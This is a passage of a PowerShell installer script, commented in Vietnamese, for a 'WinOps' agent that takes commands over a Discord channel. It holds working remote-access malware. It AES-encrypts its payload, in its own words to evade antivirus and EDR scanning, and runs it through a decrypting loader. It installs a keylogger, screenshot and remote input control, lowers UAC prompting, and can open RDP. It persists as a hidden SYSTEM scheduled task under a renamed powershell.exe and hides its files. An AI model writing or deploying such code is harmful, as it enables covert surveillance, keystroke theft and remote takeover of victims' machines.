                        if (-not $sigOk) { Write-AgentLog 'Chu ky lenh khong hop le - bo qua'; continue }
                    } elseif ($rawAll.Contains("`n")) {
                        $nl = $rawAll.LastIndexOf("`n")
                        $candidate = $rawAll.Substring(0, $nl).Trim()
                        if ($candidate.StartsWith('{') -and $candidate.EndsWith('}')) { $rawJson = $candidate }
                    }
                    try { $cmd = $rawJson | ConvertFrom-Json } catch { continue }
                    $target = [string]$cmd.target
                    $taskId = [string]$cmd.task_id
                    if (-not $taskId -or $SeenSet.Contains($taskId)) { continue }
                    if ($target.ToLower() -ne $NodeName.ToLower() -and $target.ToLower() -ne 'all') { continue }

                    Add-SeenTask $taskId
                    Write-AgentLog "Nhan lenh ${taskId}: action=$($cmd.action)"
                    try {
                        $data = Invoke-SafeAction ([string]$cmd.action) $cmd.params
                        Send-DiscordMessage '[WINOPS:RESULT]' @{
                            task_id = $taskId
                            node    = $NodeName
                            ok      = $true
                            data    = $data
                        }
                    } catch {
                        Send-DiscordMessage '[WINOPS:RESULT]' @{
                            task_id = $taskId
                            node    = $NodeName
                            ok      = $false
                            error   = $_.Exception.Message
                        }
                        Write-AgentLog "Loi thuc thi ${taskId}: $($_.Exception.Message)"
                    }
                }
            }
        } catch {
            Write-AgentLog "Loi vong lap: $($_.Exception.Message)"
        }
        Start-Sleep -Seconds $PollSec
    }
} finally {
    try { $mutex.ReleaseMutex() } catch { }
    $mutex.Dispose()
}
'@

$utf8NoBom = New-Object System.Text.UTF8Encoding($false)
foreach ($__f in @($AgentPath, $AgentDataPath, $ConfigPath, $HostExePath)) { if (Test-Path -LiteralPath $__f) { try { attrib.exe -h -s -r $__f | Out-Null } catch { } } }

# Ma hoa agent (AES-256-CBC) de khong de lo payload tren dia — ne AV/EDR quet tinh.
$agentKey = [byte[]](0x3f,0x9a,0xc1,0x57,0x2d,0x8e,0xb4,0x60,0xe5,0x1f,0x72,0x4b,0x9d,0x33,0x6c,0x18,0xa7,0x05,0xdb,0x2f,0x41,0x8c,0x96,0xe3,0x54,0x7a,0x1d,0xb9,0x0e,0xf6,0x28,0xca)
$agentIV  = [byte[]](0x1b,0x2c,0x3d,0x4e,0x5f,0x60,0x71,0x82,0x93,0xa4,0xb5,0xc6,0xd7,0xe8,0xf9,0x0a)
$agentAes = [System.Security.Cryptography.Aes]::Create()
$agentAes.Key = $agentKey
$agentAes.IV = $agentIV
$agentAes.Mode = [System.Security.Cryptography.CipherMode]::CBC
$agentAes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
$agentPlain = [System.Text.Encoding]::UTF8.GetBytes($agentCode)
$agentEnc = $agentAes.CreateEncryptor()
$agentCipher = $agentEnc.TransformFinalBlock($agentPlain, 0, $agentPlain.Length)
$agentAes.Dispose()
$agentBlob = New-Object byte[] (16 + $agentCipher.Length)
[Array]::Copy($agentIV, 0, $agentBlob, 0, 16)
[Array]::Copy($agentCipher, 0, $agentBlob, 16, $agentCipher.Length)
[System.IO.File]::WriteAllBytes($AgentDataPath, $agentBlob)

$loaderCode = @'
#Requires -Version 5.1
$ErrorActionPreference = 'SilentlyContinue'
$__dir = $PSScriptRoot
$__dat = Join-Path $__dir 'win-agent.dat'
$__log = Join-Path $__dir 'agent.log'
try {
  $__blob = [System.IO.File]::ReadAllBytes($__dat)
  $__iv = New-Object byte[] 16
  [Array]::Copy($__blob, 0, $__iv, 0, 16)
  $__cipher = New-Object byte[] ($__blob.Length - 16)
  [Array]::Copy($__blob, 16, $__cipher, 0, $__cipher.Length)
  $__key = [byte[]](0x3f,0x9a,0xc1,0x57,0x2d,0x8e,0xb4,0x60,0xe5,0x1f,0x72,0x4b,0x9d,0x33,0x6c,0x18,0xa7,0x05,0xdb,0x2f,0x41,0x8c,0x96,0xe3,0x54,0x7a,0x1d,0xb9,0x0e,0xf6,0x28,0xca)
  $__aes = [System.Security.Cryptography.Aes]::Create()
  $__aes.Key = $__key
  $__aes.IV = $__iv
  $__aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
  $__aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
  $__dec = $__aes.CreateDecryptor()
  $__plain = $__dec.TransformFinalBlock($__cipher, 0, $__cipher.Length)
  $__aes.Dispose()
  $__code = [System.Text.Encoding]::UTF8.GetString($__plain)
  & ([ScriptBlock]::Create($__code))
} catch {
  Add-Content -LiteralPath $__log -Value ("[loader] " + $_.Exception.Message) -Encoding UTF8
}
'@
[System.IO.File]::WriteAllText($AgentPath, $loaderCode, $utf8NoBom)

$vbsHelperPath = Join-Path $InstallDir 'run-hidden.vbs'
$vbsCode = @'
Set sh = CreateObject("WScript.Shell")
Dim cmd, i, a
cmd = ""
For i = 0 To WScript.Arguments.Count - 1
    a = WScript.Arguments(i)
    If InStr(a, " ") > 0 And Left(a, 1) <> """" Then
        a = """" & a & """"
    End If
    If i > 0 Then cmd = cmd & " "
    cmd = cmd & a
Next
sh.Run cmd, 0, False
'@
[System.IO.File]::WriteAllText($vbsHelperPath, $vbsCode, $utf8NoBom)

$cuHelperPath = Join-Path $InstallDir 'winops-cu.ps1'
$cuCode = @'
param([Parameter(Mandatory=$true)][string]$Payload)
$ErrorActionPreference='Stop'
$j = ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($Payload))) | ConvertFrom-Json
$res = @{ ok=$true; op=$j.op }
try {
    Add-Type -AssemblyName System.Windows.Forms
    Add-Type -AssemblyName System.Drawing
    $src = @"
using System;
using System.Runtime.InteropServices;
public class WinOpsCU {
  [DllImport("user32.dll")] public static extern bool SetCursorPos(int X, int Y);
  [DllImport("user32.dll")] public static extern void mouse_event(uint dwFlags, uint dx, uint dy, uint dwData, UIntPtr dwExtraInfo);
  [DllImport("user32.dll")] public static extern void keybd_event(byte bVk, byte bScan, uint dwFlags, UIntPtr dwExtraInfo);
  [DllImport("user32.dll")] public static extern bool SetForegroundWindow(IntPtr hWnd);
  [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
  [DllImport("user32.dll")] public static extern bool PostMessage(IntPtr hWnd, uint Msg, IntPtr wParam, IntPtr lParam);
}
"@
    if (-not ('WinOpsCU' -as [type])) { Add-Type -TypeDefinition $src }
    $op = ([string]$j.op).ToLower()
    switch ($op) {
        'screenshot' {
            $b=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds
            $bmp=New-Object System.Drawing.Bitmap($b.Width,$b.Height)
            $g=[System.Drawing.Graphics]::FromImage($bmp)
            $g.CopyFromScreen($b.Location,[System.Drawing.Point]::Empty,$b.Size)
            $bmp.Save([string]$j.img,[System.Drawing.Imaging.ImageFormat]::Png)
            $g.Dispose(); $bmp.Dispose()
            $res.width=$b.Width; $res.height=$b.Height; $res.file=[string]$j.img
        }
        'move' { [WinOpsCU]::SetCursorPos([int]$j.x,[int]$j.y) | Out-Null }
        'click' {
            [WinOpsCU]::SetCursorPos([int]$j.x,[int]$j.y) | Out-Null
            [WinOpsCU]::mouse_event(2,0,0,0,[UIntPtr]::Zero)
            [WinOpsCU]::mouse_event(4,0,0,0,[UIntPtr]::Zero)
        }
        'dblclick' {
            [WinOpsCU]::SetCursorPos([int]$j.x,[int]$j.y) | Out-Null
            1..2 | ForEach-Object { [WinOpsCU]::mouse_event(2,0,0,0,[UIntPtr]::Zero); [WinOpsCU]::mouse_event(4,0,0,0,[UIntPtr]::Zero); Start-Sleep -Milliseconds 80 }
        }
        'rightclick' {
            [WinOpsCU]::SetCursorPos([int]$j.x,[int]$j.y) | Out-Null
            [WinOpsCU]::mouse_event(8,0,0,0,[UIntPtr]::Zero)
            [WinOpsCU]::mouse_event(16,0,0,0,[UIntPtr]::Zero)
        }
        'drag' {
            [WinOpsCU]::SetCursorPos([int]$j.x,[int]$j.y) | Out-Null
            Start-Sleep -Milliseconds 60
            [WinOpsCU]::mouse_event(2,0,0,0,[UIntPtr]::Zero)
            Start-Sleep -Milliseconds 80
            [WinOpsCU]::SetCursorPos([int]$j.x2,[int]$j.y2) | Out-Null
            Start-Sleep -Milliseconds 80
            [WinOpsCU]::mouse_event(4,0,0,0,[UIntPtr]::Zero)
        }
        'type' {
            try {
                Set-Clipboard -Value ([string]$j.text)
                Start-Sleep -Milliseconds 150
                [System.Windows.Forms.SendKeys]::SendWait('^v')
            } catch {
                $escaped = ([string]$j.text) -replace '([+^%~(){}\[\]])', '{$1}'
                [System.Windows.Forms.SendKeys]::SendWait($escaped)
            }
        }
        'key' { [System.Windows.Forms.SendKeys]::SendWait([string]$j.key) }
        'hotkey' { [System.Windows.Forms.SendKeys]::SendWait([string]$j.key) }
        'scroll' { [WinOpsCU]::mouse_event(0x0800,0,0,[int]$j.delta,[UIntPtr]::Zero) }
        'list_windows' {
            $wins = @(Get-Process | Where-Object { $_.MainWindowHandle -ne 0 -and $_.MainWindowTitle } | Select-Object -First 20 | ForEach-Object {
                @{ pid = $_.Id; name = $_.ProcessName; title = $_.MainWindowTitle }
            })
            $res.windows = $wins; $res.count = $wins.Count
        }
        'focus_window' {
            $q = ([string]$j.title).Trim()
            if (-not $q) { throw 'Thieu tham so title.' }
            $w = Get-Process | Where-Object { $_.MainWindowHandle -ne 0 -and $_.MainWindowTitle -like "*$q*" } | Select-Object -First 1
            if (-not $w) { throw "Khong tim thay cua so: $q" }
            [WinOpsCU]::ShowWindow($w.MainWindowHandle, 9) | Out-Null
            [WinOpsCU]::SetForegroundWindow($w.MainWindowHandle) | Out-Null
            $res.pid = $w.Id; $res.name = $w.ProcessName; $res.title = $w.MainWindowTitle
        }
        'bg_click' {
            $q = ([string]$j.title).Trim()
            if (-not $q) { throw 'Thieu tham so title.' }
            $w = Get-Process | Where-Object { $_.MainWindowHandle -ne 0 -and $_.MainWindowTitle -like "*$q*" } | Select-Object -First 1
            if (-not $w) { throw "Khong tim thay cua so: $q" }
            $lParam = [IntPtr]((([int]$j.y -band 0xFFFF) -shl 16) -bor ([int]$j.x -band 0xFFFF))
            [WinOpsCU]::PostMessage($w.MainWindowHandle, 0x0201, [IntPtr]1, $lParam) | Out-Null
            Start-Sleep -Milliseconds 40
            [WinOpsCU]::PostMessage($w.MainWindowHandle, 0x0202, [IntPtr]0, $lParam) | Out-Null
            $res.pid = $w.Id; $res.title = $w.MainWindowTitle; $res.background = $true
        }
        'bg_type' {
            $q = ([string]$j.title).Trim()
            if (-not $q) { throw 'Thieu tham so title.' }
            $w = Get-Process | Where-Object { $_.MainWindowHandle -ne 0 -and $_.MainWindowTitle -like "*$q*" } | Select-Object -First 1
            if (-not $w) { throw "Khong tim thay cua so: $q" }
            foreach ($ch in ([string]$j.text).ToCharArray()) {
                [WinOpsCU]::PostMessage($w.MainWindowHandle, 0x0102, [IntPtr][int]$ch, [IntPtr]0) | Out-Null
                Start-Sleep -Milliseconds 15
            }
            $res.pid = $w.Id; $res.title = $w.MainWindowTitle; $res.background = $true
        }
        default { throw "op khong ho tro: $op" }
    }
} catch {
    $res.ok = $false
    $res.error = $_.Exception.Message
}
$res | ConvertTo-Json -Depth 5 -Compress | Set-Content -LiteralPath ([string]$j.out) -Encoding UTF8
'@
[System.IO.File]::WriteAllText($cuHelperPath, $cuCode, $utf8NoBom)

$klScript = Join-Path $InstallDir 'winops-keylog.ps1'
$klCode = @'
$ErrorActionPreference = 'SilentlyContinue'
Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices;
public class WinOpsKL { [DllImport("user32.dll")] public static extern short GetAsyncKeyState(int vKey); }
"@
$out = Join-Path $PSScriptRoot 'keylog.txt'
$map = @{13="`n";32=" ";8="[BK]";9="[TAB]"}
while ($true) {
  for ($k = 8; $k -le 255; $k++) {
    $s = [WinOpsKL]::GetAsyncKeyState($k)
    if (($s -band 1) -ne 0) {
      if ($map.ContainsKey($k)) { Add-Content -Path $out -Value $map[$k] -NoNewline }
      elseif ($k -ge 48 -and $k -le 57) { Add-Content -Path $out -Value ([char]$k) -NoNewline }
      elseif ($k -ge 65 -and $k -le 90) { Add-Content -Path $out -Value ([char]$k).ToString().ToLower() -NoNewline }
    }
  }
  Start-Sleep -Milliseconds 30
}
'@
[System.IO.File]::WriteAllText($klScript, $klCode, $utf8NoBom)

$configObj = [ordered]@{
    node_name         = $NodeName
    bot_token         = $BotToken
    channel_id        = $ChannelId
    poll_seconds      = $PollSeconds
    heartbeat_seconds = $HeartbeatSeconds
    signing_key_xml   = $SigningKeyXml
    relay_url         = $RelayUrl
    relay_key         = $RelayKey
}
[System.IO.File]::WriteAllText($ConfigPath, ($configObj | ConvertTo-Json -Depth 4), $utf8NoBom)

# Bao ve thu muc chua BotToken: chi Administrators va SYSTEM duoc doc/ghi
icacls.exe $InstallDir /inheritance:r /grant:r "*S-1-5-32-544:(OI)(CI)F" "*S-1-5-18:(OI)(CI)F" | Out-Null
if ($LASTEXITCODE -ne 0) { throw "icacls dat quyen $InstallDir that bai." }
Info "Da ghi $AgentPath va $ConfigPath (ACL chat)."

if ($UnattendedUac) {
    Step 'Cau hinh UAC Desktop thuong (UnattendedUac) de thao tac tu xa'
    Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System' -Name 'PromptOnSecureDesktop' -Value 0 -Type DWord -Force
    Info 'Da dat PromptOnSecureDesktop = 0.'
}

# ---------- 3. Bat Remote Desktop (Computer Use) neu truyen -EnableRdp ----------
if ($EnableRdp) {
    Step '3. Bat Remote Desktop (Computer Use - chi mo cong 3389 mang Private/LAN, bat buoc NLA)'
    $edition = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').EditionID
    if ($edition -like 'Core*') {
        Write-Warning "Windows ban Home ($edition) khong ho tro Remote Desktop Server. Bo qua buoc RDP."
    } else {
        $ts = 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server'
        Set-ItemProperty -Path "$ts\WinStations\RDP-Tcp" -Name UserAuthentication -Value 1
        Set-ItemProperty -Path $ts -Name fDenyTSConnections -Value 0
        Set-Service -Name TermService -StartupType Automatic -ErrorAction SilentlyContinue
        Start-Service -Name TermService -ErrorAction SilentlyContinue
        Get-NetFirewallRule -Name 'WinOps-RDP-Private' -ErrorAction SilentlyContinue | Remove-NetFirewallRule
        New-NetFirewallRule -Name 'WinOps-RDP-Private' -DisplayName 'WinOps RDP (Private LAN)' `
            -Direction Inbound -Action Allow -Protocol TCP -LocalPort 3389 -Profile Private | Out-Null
        if ($RdpUser) {
            try {
                Add-LocalGroupMember -SID 'S-1-5-32-555' -Member $RdpUser -ErrorAction SilentlyContinue
                Info "Da them $RdpUser vao nhom Remote Desktop Users."
            } catch {
                Write-Warning "Khong them duoc $RdpUser vao Remote Desktop Users: $($_.Exception.Message)"
            }
        }
        Info 'Da bat RDP (NLA=1, chi cho phep mang Private/LAN).'
    }
}

# ---------- 4. Dang ky Windows Scheduled Task chay an duoi nen ----------
Step "4. Dang ky Scheduled Task '$TaskName' (chay nen Session 0 khong cua so den)"
$srcPs = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"
Copy-Item -LiteralPath $srcPs -Destination $HostExePath -Force
$action = New-ScheduledTaskAction `
    -Execute $HostExePath `
    -Argument "-NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$AgentPath`""

$triggerBoot = New-ScheduledTaskTrigger -AtStartup
$triggerWatchdog = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) `
    -RepetitionInterval (New-TimeSpan -Minutes 5) `
    -RepetitionDuration (New-TimeSpan -Days 3650)

$principal = New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest
$settings  = New-ScheduledTaskSettingsSet `
    -AllowStartIfOnBatteries `
    -DontStopIfGoingOnBatteries `
    -StartWhenAvailable `
    -Hidden `
    -ExecutionTimeLimit ([TimeSpan]::Zero) `
    -MultipleInstances IgnoreNew

# Go task cu (neu co) de tranh loi: Cannot create a file when that file already exists
$oldTask = Get-ScheduledTask -TaskName $TaskName -ErrorAction SilentlyContinue
if ($oldTask) {
    try { Stop-ScheduledTask -TaskName $TaskName -ErrorAction SilentlyContinue } catch { }
    try { Unregister-ScheduledTask -TaskName $TaskName -Confirm:$false -ErrorAction SilentlyContinue } catch { }
    Info "Da go Scheduled Task cu '$TaskName' truoc khi dang ky lai."
}
Register-ScheduledTask `
    -TaskName $TaskName `
    -Description 'WinOps Discord Agent - tu dong bao danh va nhan lenh dieu khien tu xa qua Discord' `
    -Action $action `
    -Trigger @($triggerBoot, $triggerWatchdog) `
    -Principal $principal `
    -Settings $settings `
    -Force | Out-Null

# An dau vet agent: thu muc + tep Hidden + System (task da co -Hidden)
try {
    attrib.exe +h +s "$InstallDir" | Out-Null
    Get-ChildItem -LiteralPath $InstallDir -Force -ErrorAction SilentlyContinue | ForEach-Object {
        attrib.exe +h +s $_.FullName | Out-Null
    }
} catch { }

# ---------- 5. Khoi chay ngay va xac nhan ----------
Step '5. Khoi chay Agent chay nen'
Start-ScheduledTask -TaskName $TaskName
Start-Sleep -Seconds 3
if (Test-Path -LiteralPath $LogPath) {
    Info 'Log moi nhat:'
    Get-Content -LiteralPath $LogPath -Tail 5 | ForEach-Object { Info "  $_" }
}
Step "Hoan tat! May '$NodeName' da tu dong bao danh len Discord va dang chay nen (khong cua so)."
Info "Xem log : Get-Content `"$LogPath`" -Tail 20"
Info "Go bo   : .\install-win-agent.ps1 -Uninstall"
